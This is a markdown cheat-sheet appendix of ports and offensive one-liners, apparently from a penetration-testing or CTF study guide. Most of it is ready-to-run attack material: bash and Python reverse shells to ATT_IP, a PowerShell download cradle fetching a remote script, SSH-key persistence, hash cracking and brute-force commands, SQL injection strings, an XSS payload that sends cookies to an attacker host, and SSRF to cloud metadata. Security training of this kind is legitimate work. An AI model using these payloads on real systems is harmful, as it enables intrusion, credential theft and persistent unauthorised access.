---
title: "Appendix — Ports and Essential Commands"
theme: "Appendix / Reference"
language: en
tags: [appendix, ports, commands, one-liners, cheatsheet, quick-reference]
updated: 2026-09-20
---

# Appendix — Ports and Essential Commands

A field reference to keep at hand. The grimoire's most-used one-liners, by domain.

---

## Ports to know by heart

| Port | Service | Cleartext? | Interest |
|---|---|---|---|
| 21 | FTP | **Yes** | Sniffable credentials |
| 22 | SSH | No | Remote shell, pivoting, keys |
| 23 | Telnet | **Yes** | All cleartext — to be banned |
| 25 / 587 | SMTP | Yes | Mail sending, exfiltration |
| 53 | DNS | **Yes** | Tunneling, exfiltration, recon |
| 80 | HTTP | **Yes** | Web — everything readable |
| 110 / 995 | POP3 / POP3S | Yes / No | Mail receiving |
| 143 / 993 | IMAP / IMAPS | Yes / No | Mail sync |
| 443 | HTTPS | No | Encrypted web, reverse-shell channel |
| 445 | SMB | — | **EternalBlue**, lateral movement |
| 1433 | MSSQL | — | Injection, `xp_cmdshell` |
| 3306 | MySQL | — | Database |
| 3389 | RDP | No | Windows remote desktop, brute force |
| 4444 | Metasploit (default) | — | Reverse shell |
| 8080 | Alternate HTTP | Yes | Proxy, web apps |

---

## Reconnaissance (chapters 09, 20)

```bash
nmap -p- --min-rate 1000 -T4 TARGET -oN ports.txt        # all ports, fast
nmap -p 22,80,445 -sC -sV -A TARGET -oN detail.txt       # versions + scripts on open ports
nmap -sn 192.168.1.0/24                                  # live hosts (ping scan)
gobuster dir -u http://TARGET -w list.txt -x php,txt     # web directories
ffuf -u http://TARGET/FUZZ -w list.txt -fc 404           # fuzzing (hide 404s)
gobuster vhost -u http://TARGET -w subdomains.txt        # vhosts
whatweb http://TARGET                                    # technologies
```

## Linux — enumeration & escalation (chapters 01-03)

```bash
whoami; id; sudo -l                                      # who am I, what can I as root
find / -perm -4000 -type f 2>/dev/null                   # SUID binaries
getcap -r / 2>/dev/null                                  # capabilities
cat /etc/crontab; ls -la /etc/cron.*                     # scheduled tasks
grep -rniE "password|passwd" /var /etc /home 2>/dev/null # lingering secrets
find / -writable -type f 2>/dev/null | grep -v /proc     # writable files
uname -a; cat /etc/os-release                            # kernel, distro (CVE)
# LinPEAS
wget http://ATTACKER:8000/linpeas.sh; chmod +x linpeas.sh; ./linpeas.sh | tee out.txt
```

## Windows — enumeration (chapters 04-05)

```cmd
whoami /priv & whoami /groups                            :: golden privileges
systeminfo                                               :: OS, patches (CVE)
net user & net localgroup Administrators                 :: accounts, admins
findstr /S /I "password" *.*                             :: secrets
sc qc SERVICE_NAME                                       :: binary path (unquoted path)
reg query HKLM\...\CurrentVersion\Run                    :: persistence
```

```powershell
Get-LocalUser; Get-LocalGroupMember Administrators
Get-ADUser -Filter *; Get-ADGroupMember "Domain Admins"  # AD reconnaissance
IEX (New-Object Net.WebClient).DownloadString('http://ATT/x.ps1')  # download cradle
```

## Shells & transfer (chapters 02, 10)

```bash
# Listener (attacker)
nc -lvnp 4444
# Reverse shell (target)
bash -i >& /dev/tcp/ATT_IP/4444 0>&1
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("ATT_IP",4444));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/bash")'
# Stabilise
python3 -c 'import pty;pty.spawn("/bin/bash")'; export TERM=xterm    # then Ctrl+Z; stty raw -echo; fg
# File transfer
python3 -m http.server 8000                              # serve (attacker)
wget http://ATT_IP:8000/tool                             # fetch (target)
# Persistence / SSH pivot
echo "ssh-ed25519 AAAA... att" >> ~/.ssh/authorized_keys
ssh -D 9050 user@target                                  # SOCKS proxy (pivot)
```

## Crypto — cracking & decoding (chapters 12-15, 29)

```bash
hashid 'HASH'                                            # identify a hash
unshadow /etc/passwd /etc/shadow > combined.txt
john --wordlist=/usr/share/wordlists/rockyou.txt combined.txt
ssh2john id_rsa > h.txt; john --wordlist=rockyou.txt h.txt  # SSH key passphrase
hashcat -m 1000 -a 0 ntlm.txt rockyou.txt -r best64.rule # NTLM + rules
hydra -l admin -P rockyou.txt ssh://TARGET               # online brute force
echo "SGVsbG8=" | base64 -d                              # decode Base64
```

## Web — injection (chapters 18-20)

```
' OR '1'='1' --                                          # SQL auth bypass
' UNION SELECT name, pwd FROM users --                   # UNION extraction
sqlmap -r request.txt --dump                             # automated injection
<script>document.location='http://att/?c='+document.cookie</script>   # cookie theft (XSS)
?file=../../../etc/passwd                                # path traversal
?url=http://169.254.169.254/latest/meta-data/            # SSRF → cloud metadata
```

## Traffic & malware analysis (chapters 08, 28)

```bash
tcpdump -r capture.pcap -A -n                            # read a pcap (ASCII)
tcpdump -r capture.pcap -A -n | grep -a "User-Agent:" | sort -u
sha256sum malware.bin                                    # IOC (→ VirusTotal)
strings -e l malware.bin | grep -iE "http|vmware"        # strings (anti-VM)
volatility -f dump.mem windows.malfind                   # injected code (RWX)
```

---

## See also

- [[../themes/06-networking-models-protocols]] — ports and protocols in detail
- [[../themes/01-linux-command-line]] — the fundamental Linux commands
- [[snort-cheatsheet]] — the Snort cheat sheet
- [[mitre-attack]] — the ATT&CK / MBC / MAEC classification
